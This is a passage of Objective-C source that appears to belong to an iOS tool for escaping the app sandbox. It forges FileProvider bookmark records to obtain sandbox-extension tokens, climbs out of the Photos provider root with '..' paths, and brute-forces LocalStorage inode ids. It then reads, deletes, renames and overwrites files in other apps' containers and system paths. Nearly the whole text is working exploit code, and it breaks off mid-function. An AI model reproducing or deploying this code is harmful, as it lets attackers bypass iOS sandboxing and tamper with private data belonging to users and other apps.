    // 2b. A device with no iCloud Drive has no com~apple~CloudDocs, but our own
    // Documents is still a LocalStorage File Provider domain (UIFileSharingEnabled +
    // LSSupportsOpeningDocumentsInPlace), so its bookmark can carry a real 0x2070 blob
    // without any bootstrap. The daemon does not verify the blob against provider/item,
    // so this one is as usable as CloudDocs' for the Photos/LocalStorage swap.
    if (!bm || !blob.length) {
        NSString *own = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
        if (ExtractCarrier(own, &bm, &blob, &ownErr)) source = @"own Documents";
    }

    // 3. LocalStorage carrier: an App Group's File Provider Storage.
    if (!bm || !blob.length) {
        NSString *agRoot = @"/private/var/mobile/Containers/Shared/AppGroup";
        NSArray<NSString *> *groups =
            [NSFileManager.defaultManager contentsOfDirectoryAtPath:agRoot error:nil];
        if (!groups.count) {
            BootstrapScope(agRoot);
            groups = [NSFileManager.defaultManager contentsOfDirectoryAtPath:agRoot error:nil];
        }
        for (NSString *uuid in groups) {
            NSString *gdir = [agRoot stringByAppendingPathComponent:uuid];
            NSString *fps = [gdir stringByAppendingPathComponent:@"File Provider Storage"];
            struct stat st = {0};
            if (lstat(fps.fileSystemRepresentation, &st) != 0) {
                BootstrapScope(gdir);
                if (lstat(fps.fileSystemRepresentation, &st) != 0) continue;
            }
            if (ScanCarrierDir(fps, 2, &bm, &blob)) {
                source = @"File Provider Storage";
                break;
            }
        }
    }

    if (!bm || !blob.length) {
        reason = [NSString stringWithFormat:
                  @"no FileProvider carrier (docsBM=%@, cloud=%@, own=%@)",
                  docsBM.length ? @"ok" : (docsBMErr ?: @"nil"),
                  cloudErr ?: @"no-0x2070", ownErr ?: @"no-0x2070"];
        L(@"carrier: %@", reason);
        [lock lock];
        gCarrierError = reason;
        gCarrierFailedAt = [NSDate timeIntervalSinceReferenceDate];
        [lock unlock];
        if (outErr) *outErr = reason;
        return NO;
    }

    NSString *domain = @"";
    NSData *rec = BMRecordFor(bm, 0x2070, NULL);
    NSString *fpid = rec.length
        ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    NSArray<NSString *> *parts = [fpid componentsSeparatedByString:@"/"];
    if (parts.count >= 4) domain = parts[3] ?: @"";

    [lock lock];
    gCarrierBM = bm;
    gCarrierBlob = blob;
    gCarrierDomain = domain;
    gCarrierSource = source;
    gCarrierError = nil;
    gCarrierFailedAt = 0;
    [lock unlock];
    L(@"carrier: ready via %@ (blob %lu B)", source ?: @"?", (unsigned long)blob.length);

    if (outBM) *outBM = bm;
    if (outBlob) *outBlob = blob;
    if (outDomain) *outDomain = domain;
    if (outErr) *outErr = nil;
    return YES;
}

/// One forged-item probe, M7C10 shaped: carrier → `fp:/blob/provider/domain/item` →
/// rebuild key 0x2070 → resolve (4 s) → consume scope. "granted" means a token came
/// back; the caller still has to verify the target is actually openable.
static NSDictionary *ProbeProviderItem(NSString *prov, NSString *domain, NSString *item) {
    NSData *bm = nil;
    NSString *blob = nil, *dom = nil, *carrierErr = nil;
    if (!FPCarrier(&bm, &blob, &dom, &carrierErr))
        return @{ @"state": @"carrier-error",
                  @"error": [NSString stringWithFormat:@"no carrier: %@", carrierErr ?: @"?"] };

    NSString *fpid = FPIDMake(blob, prov, domain ?: @"", item);
    // Keep the bookmark's own record type for 0x2070. It is 0x0101 on the builds
    // tested so far, but an OS that stores the fp id as a different string type would
    // refuse or crash on a forged record that changes it.
    uint32_t recType = 0x0101;
    BMRecordFor(bm, 0x2070, &recType);
    NSString *er = nil;
    NSData *forged = RebuildWithKey(bm, 0x2070,
        [fpid dataUsingEncoding:NSUTF8StringEncoding], recType, NO, &er);
    if (!forged)
        return @{ @"state": @"error", @"error": er ?: @"bookmark rebuild failed", @"fpid": fpid };

    NSString *u = nil, *err = nil;
    NSData *sc = nil;
    BOOL ok = HDResolveBookmark(forged, &u, &sc, 4.0, &err);
    NSString *variant = @"rebuild";
    if (!ok && gConnDead) {
        // The daemon dropped the channel rather than answer. Retry the same fp id as
        // a minimal TOC patch: iOS 15.8.4 resolves the untouched layout fine, so the
        // re-serialization may be what it cannot parse.
        NSData *patched = PatchKey(bm, 0x2070,
            [fpid dataUsingEncoding:NSUTF8StringEncoding], recType, &er);
        if (patched) {
            NSDictionary *c = hd_connect();
            if ([c[@"ok"] boolValue]) {
                u = nil; err = nil; sc = nil;
                ok = HDResolveBookmark(patched, &u, &sc, 6.0, &err);
                variant = @"patch";
            }
        }
    }
    if (!ok)
        return @{ @"state": @"refused", @"error": err ?: @"resolve failed",
                  @"fpid": fpid, @"url": u ?: @"", @"variant": variant };
    int64_t handle = ConsumeScope(sc);
    NSString *real = NormalizedPrivatePath(u);
    return @{ @"state": @"granted", @"path": real ?: @"", @"url": u ?: @"", @"fpid": fpid,
              @"tokenClass": TokenClass(sc), @"tokenBytes": @(sc.length),
              @"handle": @(handle), @"tokenPreview": TokenPreview(sc),
              @"variant": variant };
}

#pragma mark - granting: M7C10 walk, fid, photos, plain

/// path -> inode known to be reachable through LocalStorage's `fid=` namespace. The map
/// is a cache, not a source of truth: a miss falls through to lstat or the fid walk.
/// Guarded because probe helpers also run from background tasks.
static NSMutableDictionary<NSString *, NSNumber *> *gInoOf = nil;
static BOOL gTriedRootScan = NO;

static NSLock *InodeLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

static NSNumber *CachedInode(NSString *path) {
    NSLock *lock = InodeLock();
    [lock lock];
    NSNumber *n = gInoOf[path];
    [lock unlock];
    return n;
}

static void CacheInode(NSString *path, unsigned long long ino) {
    if (!path.length || !ino) return;
    NSLock *lock = InodeLock();
    [lock lock];
    if (!gInoOf) gInoOf = [NSMutableDictionary dictionary];
    gInoOf[path] = @(ino);
    [lock unlock];
}

/// M7C10's whitelist, plus the system container root: app bundles live under
/// /private/var/containers/Bundle/Application, outside the home data root, and the
/// same Photos traversal can name them. Everything else stays refused until the
/// path probe proves a route can reach it.
static BOOL SupportedPath(NSString *canonical) {
    return [canonical isEqualToString:@"/private/var/mobile"]
        || [canonical isEqualToString:@"/private/var/mobile/Containers"]
        || [canonical hasPrefix:@"/private/var/mobile/Containers/"]
        || [canonical isEqualToString:@"/private/var/mobile/Media"]
        || [canonical hasPrefix:@"/private/var/mobile/Media/"]
        || [canonical isEqualToString:@"/private/var/mobile/Library"]
        || [canonical hasPrefix:@"/private/var/mobile/Library/"]
        || [canonical isEqualToString:@"/private/var/containers"]
        || [canonical hasPrefix:@"/private/var/containers/"];
}

/// Does the process itself have access now? This, not the token, is the real test:
/// a token can arrive and still not cover the path the caller asked about.
static BOOL VerifyOpenable(NSString *canonical) {
    const char *p = canonical.fileSystemRepresentation;
    if (!p) return NO;
    struct stat st = {0};
    if (lstat(p, &st) != 0) return NO;
    if (S_ISDIR(st.st_mode)) {
        DIR *d = opendir(p);
        if (!d) return NO;
        closedir(d);
        return YES;
    }
    int fd = open(p, O_RDONLY | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) return NO;
    close(fd);
    return YES;
}

/// Walk the inode of a path the sandbox hides, one component at a time. Each parent is
/// granted through `fid=<curIno>` first, which makes it listable, and `readdir` then
/// names the child's inode without a stat. Nothing is written.
static unsigned long long WalkInode(NSString *canonical) {
    if (!SupportedPath(canonical)) return 0;
    // The walk is anchored at the home root; anything else has no starting inode.
    if (![canonical isEqualToString:@"/private/var/mobile"] &&
        ![canonical hasPrefix:@"/private/var/mobile/"]) return 0;

    NSNumber *cached = CachedInode(canonical);
    if (cached.unsignedLongLongValue) return cached.unsignedLongLongValue;

    unsigned long long rootIno = CachedInode(@"/private/var/mobile").unsignedLongLongValue;
    BOOL alreadyTriedRoot;
    NSLock *lock = InodeLock();
    [lock lock];
    alreadyTriedRoot = gTriedRootScan;
    [lock unlock];
    if (!rootIno) {
        struct stat mst = {0};
        if (lstat("/private/var/mobile", &mst) == 0 && mst.st_ino > 0) {
            rootIno = mst.st_ino;
        } else if (!alreadyTriedRoot) {
            [lock lock]; gTriedRootScan = YES; [lock unlock];
            for (unsigned long long i = 1; i <= 512; i++) {
                NSDictionary *r = ProbeProviderItem(@"com.apple.FileProvider.LocalStorage", @"",
                                                    [NSString stringWithFormat:@"fid=%llu", i]);
                if ([r[@"state"] isEqualToString:@"granted"] &&
                    [r[@"path"] isEqualToString:@"/private/var/mobile"]) {
                    rootIno = i;
                    break;
                }
            }
        }
        if (rootIno) CacheInode(@"/private/var/mobile", rootIno);
    }
    if (!rootIno) return 0;
    if ([canonical isEqualToString:@"/private/var/mobile"]) return rootIno;

    NSArray<NSString *> *comps = canonical.pathComponents; // "/", "private", "var", "mobile", …
    if (comps.count < 4) return 0;

    NSString *curPath = @"/private/var/mobile";
    unsigned long long curIno = rootIno;
    for (NSUInteger i = 4; i < comps.count; i++) {
        NSString *want = comps[i];
        NSString *nextPath = [curPath stringByAppendingPathComponent:want];

        NSNumber *step = CachedInode(nextPath);
        if (step.unsignedLongLongValue) {
            curIno = step.unsignedLongLongValue;
            curPath = nextPath;
            continue;
        }

        struct stat childStat = {0};
        if (lstat(nextPath.fileSystemRepresentation, &childStat) == 0 && childStat.st_ino > 0) {
            curIno = childStat.st_ino;
            curPath = nextPath;
            CacheInode(curPath, curIno);
            continue;
        }

        NSDictionary *r = ProbeProviderItem(@"com.apple.FileProvider.LocalStorage", @"",
                                            [NSString stringWithFormat:@"fid=%llu", curIno]);
        if (![r[@"state"] isEqualToString:@"granted"]) return 0;

        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) return 0;
        unsigned long long nextIno = 0;
        struct dirent *e = NULL;
        while ((e = readdir(d)) != NULL) {
            if (strcmp(e->d_name, want.fileSystemRepresentation) == 0) {
                nextIno = e->d_ino;
                break;
            }
        }
        closedir(d);
        if (!nextIno) return 0;

        curIno = nextIno;
        curPath = nextPath;
        CacheInode(curPath, curIno);
    }
    return curIno;
}

/// Photos provider route: climb out of the Photos item root with `..` until the path
/// matches. M7C10 maps /private/var/mobile and the Media/Containers roots explicitly
/// because PhotosFS roots one level deeper than LocalStorage does.
static NSDictionary *TryPhotosRoute(NSString *canonical) {
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *item = nil;

    if ([canonical isEqualToString:@"/private/var/mobile"]) {
        item = @"../../../../..";
    } else if ([canonical isEqualToString:mediaRoot]) {
        item = @"../../../../../Media";
    } else if ([canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../../Media" stringByAppendingString:
                [canonical substringFromIndex:mediaRoot.length]];
    } else if ([canonical isEqualToString:containersRoot]) {
        item = @"../../../..";
    } else if ([canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../" stringByAppendingString:
                [canonical substringFromIndex:containersRoot.length + 1]];
    } else if ([canonical hasPrefix:@"/private/var/"]) {
        // Library and the system container root: climb from the Photos root to the
        // common ancestor, then descend. Whether the daemon lets the item path cross
        // above its own root is what decides; the caller still verifies the open.
        item = PhotosItemFor(canonical);
    } else {
        return @{ @"ok": @NO, @"skip": @YES, @"error": @"not a Media/Containers path" };
    }

    NSDictionary *r = ProbeProviderItem(@"com.apple.mobileslideshow.PhotosFileProvider",
                                        @"", item);
    if (![r[@"state"] isEqualToString:@"granted"])
        return @{ @"ok": @NO, @"error": r[@"error"] ?: @"no token", @"item": item };
    if (!VerifyOpenable(canonical))
        return @{ @"ok": @NO, @"item": item, @"tokenClass": r[@"tokenClass"] ?: @"none",
                  @"tokenBytes": r[@"tokenBytes"] ?: @0, @"handle": r[@"handle"] ?: @(-1),
                  @"error": [NSString stringWithFormat:@"resolved %@ but denied (%s)",
                             r[@"path"] ?: @"?", strerror(errno)] };
    return @{ @"ok": @YES, @"route": @"photos", @"path": canonical, @"item": item,
              @"resolved": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"none",
              @"tokenBytes": r[@"tokenBytes"] ?: @0, @"handle": r[@"handle"] ?: @(-1),
              @"tokenPreview": r[@"tokenPreview"] ?: @"" };
}

/// LocalStorage route: `fid=<inode>` of the target. Uses lstat when the sandbox already
/// exposes the path, otherwise walks down from the home root.
static NSDictionary *TryFidRoute(NSString *canonical) {
    if (!SupportedPath(canonical))
        return @{ @"ok": @NO, @"error": @"path outside /private/var/mobile" };
    unsigned long long ino = 0;
    struct stat st = {0};
    if (lstat(canonical.fileSystemRepresentation, &st) == 0 && st.st_ino > 0) {
        ino = st.st_ino;
    } else {
        ino = WalkInode(canonical);
    }
    if (!ino) return @{ @"ok": @NO, @"error": @"inode unknown" };

    NSDictionary *r = ProbeProviderItem(@"com.apple.FileProvider.LocalStorage", @"",
                                        [NSString stringWithFormat:@"fid=%llu", ino]);
    if (![r[@"state"] isEqualToString:@"granted"])
        return @{ @"ok": @NO, @"ino": @(ino), @"error": r[@"error"] ?: @"no token" };
    if (!VerifyOpenable(canonical))
        return @{ @"ok": @NO, @"ino": @(ino), @"tokenClass": r[@"tokenClass"] ?: @"none",
                  @"tokenBytes": r[@"tokenBytes"] ?: @0, @"handle": r[@"handle"] ?: @(-1),
                  @"error": [NSString stringWithFormat:@"fid=%llu resolved %@ but denied (%s)",
                             ino, r[@"path"] ?: @"?", strerror(errno)] };
    return @{ @"ok": @YES, @"route": @"fid", @"path": canonical, @"ino": @(ino),
              @"resolved": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"none",
              @"tokenBytes": r[@"tokenBytes"] ?: @0, @"handle": r[@"handle"] ?: @(-1),
              @"tokenPreview": r[@"tokenPreview"] ?: @"" };
}

/// Plain route: bookmark the path itself. Only useful for paths the process can stat,
/// since bookmarkDataWithOptions: fails with ENOENT on hidden ones — but it needs no
/// carrier, so it stays last as the fallback.
static NSDictionary *TryPlainRoute(NSString *canonical) {
    NSString *bmErr = nil;
    NSData *bm = BookmarkFor(canonical, &bmErr);
    if (!bm.length)
        return @{ @"ok": @NO, @"error": bmErr ?: @"bookmark failed" };
    NSString *u = nil, *err = nil;
    NSData *sc = nil;
    if (!HDResolveBookmark(bm, &u, &sc, 4.0, &err))
        return @{ @"ok": @NO, @"error": err ?: @"resolve failed" };
    int64_t handle = ConsumeScope(sc);
    if (handle < 0)
        return @{ @"ok": @NO, @"error": @"sandbox_extension_consume failed" };
    if (!VerifyOpenable(canonical))
        return @{ @"ok": @NO, @"tokenClass": TokenClass(sc), @"tokenBytes": @(sc.length),
                  @"handle": @(handle),
                  @"error": [NSString stringWithFormat:@"still denied (%s)", strerror(errno)] };
    return @{ @"ok": @YES, @"route": @"plain", @"path": canonical, @"resolved": u ?: @"",
              @"tokenClass": TokenClass(sc), @"tokenBytes": @(sc.length),
              @"handle": @(handle), @"tokenPreview": TokenPreview(sc) };
}

/// The whole ladder, in M7C10's order: Photos traversal, then LocalStorage inode, then
/// a plain bookmark. Success means the process can open the path afterwards.
static NSDictionary *HDGrantEngine(NSString *canonical) {
    if (!SupportedPath(canonical))
        return @{ @"ok": @NO, @"stage": @"path",
                  @"error": @"path must be under /private/var/mobile/{Media,Containers,Library} "
                            @"or /private/var/containers" };
    if (!gConn || gConnDead) {
        NSDictionary *c = hd_connect();
        if (!gConn)
            return @{ @"ok": @NO, @"stage": @"connect",
                      @"error": c[@"error"] ?: @"connect failed" };
    }
    if (VerifyOpenable(canonical))
        return @{ @"ok": @YES, @"stage": @"done", @"path": canonical, @"route": @"already",
                  @"tokenClass": @"none", @"tokenBytes": @0, @"handle": @(-1),
                  @"routes": @{ @"already": @"openable before grant" } };
    if ([NSThread isMainThread])
        return @{ @"ok": @NO, @"stage": @"main-thread",
                  @"error": @"grant must run off the main thread" };

    L(@"grant %@", canonical);
    NSDictionary *photos = TryPhotosRoute(canonical);
    if ([photos[@"ok"] boolValue]) return photos;
    NSDictionary *fid = TryFidRoute(canonical);
    if ([fid[@"ok"] boolValue]) return fid;
    NSDictionary *plain = TryPlainRoute(canonical);
    if ([plain[@"ok"] boolValue]) return plain;

    NSString *detail = [NSString stringWithFormat:@"photos=%@, fid=%@, plain=%@",
                        photos[@"skip"] ? @"skip" : (photos[@"error"] ?: @"?"),
                        fid[@"error"] ?: @"?", plain[@"error"] ?: @"?"];
    L(@"  failed: %@", detail);
    return @{ @"ok": @NO, @"stage": @"refused", @"path": canonical,
              @"tokenClass": plain[@"tokenClass"] ?: fid[@"tokenClass"] ?: @"none",
              @"tokenBytes": plain[@"tokenBytes"] ?: fid[@"tokenBytes"] ?: @0,
              @"handle": plain[@"handle"] ?: fid[@"handle"] ?: @(-1),
              @"error": detail,
              @"routes": @{ @"photos": photos[@"error"] ?: @"skip",
                            @"fid": fid[@"error"] ?: @"?",
                            @"plain": plain[@"error"] ?: @"?" } };
}

/// Swift entry points kept from the old API. Both run the same M7C10 ladder; the names
/// only tell the UI which route it *expected*, not which one wins.
NSDictionary *hd_photos_grant(NSString *path) {
    NSString *canonical = NormalizedPrivatePath(path);
    NSDictionary *r = HDGrantEngine(canonical);
    BOOL ok = [r[@"ok"] boolValue];
    return @{ @"ok": @(ok), @"path": canonical ?: @"", @"url": r[@"resolved"] ?: canonical ?: @"",
              @"tokenClass": r[@"tokenClass"] ?: @"none", @"tokenBytes": r[@"tokenBytes"] ?: @0,
              @"handle": r[@"handle"] ?: @(-1), @"route": r[@"route"] ?: @"none",
              @"writable": @(canonical.length &&
                             access(canonical.fileSystemRepresentation, W_OK) == 0),
              @"stage": r[@"stage"] ?: (ok ? @"done" : @"refused"),
              @"error": r[@"error"] ?: @"", @"detail": r[@"error"] ?: @"",
              @"routes": r[@"routes"] ?: @{} };
}

NSDictionary *hd_fid_grant(NSString *path) {
    NSString *canonical = NormalizedPrivatePath(path);
    NSDictionary *r = HDGrantEngine(canonical);
    BOOL ok = [r[@"ok"] boolValue];
    return @{ @"ok": @(ok), @"path": canonical ?: @"", @"resolved": r[@"resolved"] ?: canonical ?: @"",
              @"ino": r[@"ino"] ?: @0,
              @"tokenClass": r[@"tokenClass"] ?: @"none", @"tokenBytes": r[@"tokenBytes"] ?: @0,
              @"handle": r[@"handle"] ?: @(-1), @"route": r[@"route"] ?: @"none",
              @"writable": @(canonical.length &&
                             access(canonical.fileSystemRepresentation, W_OK) == 0),
              @"stage": r[@"stage"] ?: (ok ? @"done" : @"refused"),
              @"error": r[@"error"] ?: @"", @"detail": r[@"error"] ?: @"",
              @"routes": r[@"routes"] ?: @{} };
}

#pragma mark - mutations

/// Uniform failure shape. The message names the syscall so EPERM/EACCES is not
/// confused with ENOENT when a token turns out to be read-only.
static NSDictionary *IOFailure(NSString *op, NSString *path, int e) {
    return @{ @"ok": @NO, @"path": path ?: @"", @"errnoValue": @(e),
              @"error": [NSString stringWithFormat:@"%@: %s (errno %d)", op,
                         strerror(e), e] };
}

/// Directory entries live behind the directory's own token, so every mutation grants
/// the parent, not the target. Returns the engine's dictionary on failure.
static NSDictionary *GrantParent(NSString *canonical) {
    NSString *parent = NormalizedPrivatePath(canonical.stringByDeletingLastPathComponent);
    if (!SupportedPath(parent))
        return @{ @"ok": @NO, @"stage": @"parent",
                  @"error": [NSString stringWithFormat:@"parent outside the whitelist: %@",
                             parent] };
    return HDGrantEngine(parent);
}

NSDictionary *hd_remove(NSString *path) {
    NSString *canonical = NormalizedPrivatePath(path);
    if (!SupportedPath(canonical))
        return @{ @"ok": @NO, @"error": @"path outside /private/var/mobile" };
    NSDictionary *pg = GrantParent(canonical);
    if (![pg[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-parent",
                  @"error": pg[@"error"] ?: @"parent not granted" };

    struct stat st = {0};
    if (lstat(canonical.fileSystemRepresentation, &st) != 0)
        return IOFailure(@"lstat", canonical, errno);
    BOOL isDir = S_ISDIR(st.st_mode);
    int rc = isDir ? rmdir(canonical.fileSystemRepresentation)
                   : unlink(canonical.fileSystemRepresentation);
    if (rc != 0) return IOFailure(isDir ? @"rmdir" : @"unlink", canonical, errno);
    return @{ @"ok": @YES, @"path": canonical, @"kind": isDir ? @"dir" : @"file" };
}

NSDictionary *hd_rename(NSString *from, NSString *to) {
    NSString *src = NormalizedPrivatePath(from), *dst = NormalizedPrivatePath(to);
    if (!SupportedPath(src) || !SupportedPath(dst))
        return @{ @"ok": @NO, @"error": @"source or destination outside /private/var/mobile" };

    NSDictionary *gs = GrantParent(src);
    if (![gs[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-source",
                  @"error": gs[@"error"] ?: @"source parent not granted" };
    if (![src.stringByDeletingLastPathComponent
          isEqualToString:dst.stringByDeletingLastPathComponent]) {
        NSDictionary *gd = GrantParent(dst);
        if (![gd[@"ok"] boolValue])
            return @{ @"ok": @NO, @"stage": @"grant-destination",
                      @"error": gd[@"error"] ?: @"destination parent not granted" };
    }

    if (rename(src.fileSystemRepresentation, dst.fileSystemRepresentation) != 0)
        return IOFailure(@"rename", src, errno);
    return @{ @"ok": @YES, @"from": src, @"to": dst };
}

NSDictionary *hd_copy(NSString *from, NSString *to) {
    NSString *src = NormalizedPrivatePath(from), *dst = NormalizedPrivatePath(to);
    if (!SupportedPath(src) || !SupportedPath(dst))
        return @{ @"ok": @NO, @"error": @"source or destination outside /private/var/mobile" };

    NSDictionary *gs = GrantParent(src);
    if (![gs[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-source",
                  @"error": gs[@"error"] ?: @"source parent not granted" };
    NSDictionary *gd = GrantParent(dst);
    if (![gd[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-destination",
                  @"error": gd[@"error"] ?: @"destination parent not granted" };

    NSError *err = nil;
    if (![NSFileManager.defaultManager copyItemAtPath:src toPath:dst error:&err])
        return @{ @"ok": @NO, @"path": dst,
                  @"error": [NSString stringWithFormat:@"copy: %@",
                             err.localizedDescription ?: @"failed"],
                  @"errnoValue": @((int)err.code) };
    return @{ @"ok": @YES, @"from": src, @"to": dst };
}

NSDictionary *hd_mkdir(NSString *path) {
    NSString *canonical = NormalizedPrivatePath(path);
    if (!SupportedPath(canonical))
        return @{ @"ok": @NO, @"error": @"path outside /private/var/mobile" };
    NSDictionary *pg = GrantParent(canonical);
    if (![pg[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-parent",
                  @"error": pg[@"error"] ?: @"parent not granted" };

    if (mkdir(canonical.fileSystemRepresentation, 0755) != 0 && errno != EEXIST)
        return IOFailure(@"mkdir", canonical, errno);
    return @{ @"ok": @YES, @"path": canonical };
}

NSDictionary *hd_write(NSString *path, NSData *data) {
    NSString *canonical = NormalizedPrivatePath(path);
    if (!SupportedPath(canonical))
        return @{ @"ok": @NO, @"error": @"path outside /private/var/mobile" };
    NSDictionary *pg = GrantParent(canonical);
    if (![pg[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-parent",
                  @"error": pg[@"error"] ?: @"parent not granted" };

    int fd = open(canonical.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (fd < 0) return IOFailure(@"open", canonical, errno);
    const uint8_t *bytes = data.bytes;
    NSUInteger written = 0;
    while (written < data.length) {
        ssize_t n = write(fd, bytes + written, data.length - written);
        if (n < 0) {
            int e = errno;
            close(fd);
            return IOFailure(@"write", canonical, e);
        }
        written += (NSUInteger)n;
    }
    if (close(fd) != 0) return IOFailure(@"close", canonical, errno);
    return @{ @"ok": @YES, @"path": canonical, @"bytes": @(data.length) };
}

#pragma mark - container names

/// Declared here rather than imported: MobileCoreServices ships no public header.
/// Only selectors we actually call are declared, and every class is checked with
/// NSClassFromString before use, so a missing framework degrades to no names.
@interface LSApplicationWorkspace : NSObject
+ (instancetype)defaultWorkspace;
- (NSArray *)allApplications;
@end

@interface LSApplicationProxy : NSObject
- (NSString *)bundleIdentifier;
- (NSString *)localizedName;
- (NSURL *)dataContainerURL;
- (NSURL *)bundleContainerURL;
@end

/// Map the UUID that names each app's data / bundle container to its bundle id and
/// display name. The containers root lists bare UUIDs, so without this the browser
/// shows rows nobody can identify. LSApplicationWorkspace is private, but it answers
/// in-process; reading each container's MCM metadata plist instead would need one
/// sandbox extension per app.
/// Called from ShimRunner's serial queue, so the cache needs no lock.
NSDictionary *hd_app_map(NSString *dir) {
    static NSString *cachedDir;
    static NSDictionary *cachedMap;
    static NSTimeInterval cachedAt;

    if (!dir.length) return @{};
    NSTimeInterval now = NSDate.timeIntervalSinceReferenceDate;
    if (cachedMap && [cachedDir isEqualToString:dir] && now - cachedAt < 60) return cachedMap;

    Class wsClass = NSClassFromString(@"LSApplicationWorkspace");
    if (!wsClass) return @{};
    LSApplicationWorkspace *ws = [wsClass defaultWorkspace];
    if (![ws respondsToSelector:@selector(allApplications)]) return @{};

    NSArray *apps = [ws allApplications];
    NSMutableDictionary *map = [NSMutableDictionary dictionaryWithCapacity:apps.count * 2];
    for (id app in apps) {
        if (![app isKindOfClass:NSClassFromString(@"LSApplicationProxy")]) continue;
        LSApplicationProxy *proxy = (LSApplicationProxy *)app;
        NSString *bid = [proxy respondsToSelector:@selector(bundleIdentifier)]
                            ? proxy.bundleIdentifier : nil;
        NSString *name = [proxy respondsToSelector:@selector(localizedName)]
                             ? proxy.localizedName : nil;
        NSArray *urls = @[];
        if ([proxy respondsToSelector:@selector(dataContainerURL)])
            urls = [urls arrayByAddingObject:proxy.dataContainerURL ?: [NSNull null]];
        if ([proxy respondsToSelector:@selector(bundleContainerURL)])
            urls = [urls arrayByAddingObject:proxy.bundleContainerURL ?: [NSNull null]];
        for (id u in urls) {
            if (![u isKindOfClass:NSURL.class]) continue;
            NSString *key = [(NSURL *)u path].lastPathComponent;
            if (!key.length) continue;
            map[key] = @{ @"bundleId": bid ?: @"", @"name": name.length ? name : (bid ?: @"") };
        }
    }

    cachedDir = [dir copy];
    cachedMap = [map copy];
    cachedAt = now;
    return cachedMap;
}

#pragma mark - path probe

/// Photos item path for any absolute target. M7C10's constants say the Photos
/// provider root sits five levels under /private/var/mobile, so `..` five times
/// names the home root; from there the target is reached by climbing to the common
/// ancestor and descending. Whether the provider daemon normalises a climb past its
/// own root is exactly what the probe measures.
static NSString *PhotosItemFor(NSString *canonical) {
    static NSString *const base = @"/private/var/mobile";
    NSArray<NSString *> *b = base.pathComponents;
    NSArray<NSString *> *t = canonical.pathComponents;
    NSUInteger i = 0;
    while (i < b.count && i < t.count && [b[i] isEqualToString:t[i]]) i++;
    NSMutableArray<NSString *> *parts = [NSMutableArray arrayWithObject:@"../../../../.."];
    for (NSUInteger j = i; j < b.count; j++) [parts addObject:@".."];
    for (NSUInteger j = i; j < t.count; j++) [parts addObject:t[j]];
    return [parts componentsJoinedByString:@"/"];
}

/// Try every route on an arbitrary absolute path, with the whitelist off. Each route
/// consumes whatever scope it receives, then the real question is asked: can this
/// process open the path now?
NSDictionary *hd_probe_path(NSString *path) {
    NSString *canonical = NormalizedPrivatePath(path);
    if (!canonical.length || ![canonical hasPrefix:@"/"])
        return @{ @"ok": @NO, @"error": @"need an absolute path" };
    if ([NSThread isMainThread])
        return @{ @"ok": @NO, @"stage": @"main-thread", @"error": @"probe must run off the main thread" };
    if (!gConn || gConnDead) {
        NSDictionary *c = hd_connect();
        if (!gConn)
            return @{ @"ok": @NO, @"stage": @"connect",
                      @"error": c[@"error"] ?: @"connect failed" };
    }

    struct stat st = {0};
    BOOL statable = (lstat(canonical.fileSystemRepresentation, &st) == 0);
    BOOL before = VerifyOpenable(canonical);

    NSMutableDictionary *routes = [NSMutableDictionary dictionary];

    NSString *item = PhotosItemFor(canonical);
    NSMutableDictionary *ph = [(ProbeProviderItem(@"com.apple.mobileslideshow.PhotosFileProvider",
                                                  @"", item) ?: @{}) mutableCopy];
    ph[@"item"] = item;
    ph[@"openableAfter"] = @(VerifyOpenable(canonical));
    if ([ph[@"path"] isKindOfClass:NSString.class] && [ph[@"path"] length])
        ph[@"resolvedOpenable"] = @(VerifyOpenable(ph[@"path"]));
    routes[@"photos"] = ph;

    unsigned long long ino = statable ? (unsigned long long)st.st_ino : 0;
    if (!ino && SupportedPath(canonical)) ino = WalkInode(canonical);
    if (ino) {
        NSMutableDictionary *fd =
            [(ProbeProviderItem(@"com.apple.FileProvider.LocalStorage", @"",
                                [NSString stringWithFormat:@"fid=%llu", ino]) ?: @{}) mutableCopy];
        fd[@"fid"] = @(ino);
        fd[@"openableAfter"] = @(VerifyOpenable(canonical));
        // A fid can resolve to a different path than the one asked about — inode
        // numbering is not shared with the provider's namespace — so report what
        // the token actually unlocked, not just whether the target opened.
        if ([fd[@"path"] isKindOfClass:NSString.class] && [fd[@"path"] length])
            fd[@"resolvedOpenable"] = @(VerifyOpenable(fd[@"path"]));
        routes[@"fid"] = fd;
    } else {
        routes[@"fid"] = @{ @"state": @"skip",
                            @"error": @"inode unknown — lstat failed and the path is outside the walkable root" };
    }

    NSMutableDictionary *pl = [(TryPlainRoute(canonical) ?: @{}) mutableCopy];
    pl[@"openableAfter"] = @(VerifyOpenable(canonical));
    routes[@"plain"] = pl;

    BOOL after = VerifyOpenable(canonical);
    NSMutableArray *won = [NSMutableArray array];
    for (NSString *k in @[@"photos", @"fid", @"plain"]) {
        if ([routes[k][@"openableAfter"] boolValue]) [won addObject:k];
    }
    return @{ @"ok": @(before || after), @"path": canonical,
              @"statable": @(statable), @"openableBefore": @(before),
              @"openableAfter": @(after), @"won": won, @"routes": routes,
              @"error": (before || after) ? @"" : @"no route made the path openable" };
}

/// Resolve a range of LocalStorage fids and report every distinct path the provider
/// hands back. Unlike WalkInode, this starts nowhere in particular: it asks the
/// provider to name whatever fids exist in its namespace, which is how a path outside
/// the home root would show up if the provider can express one.
NSDictionary *hd_fid_sweep(unsigned long long from, unsigned long long to) {
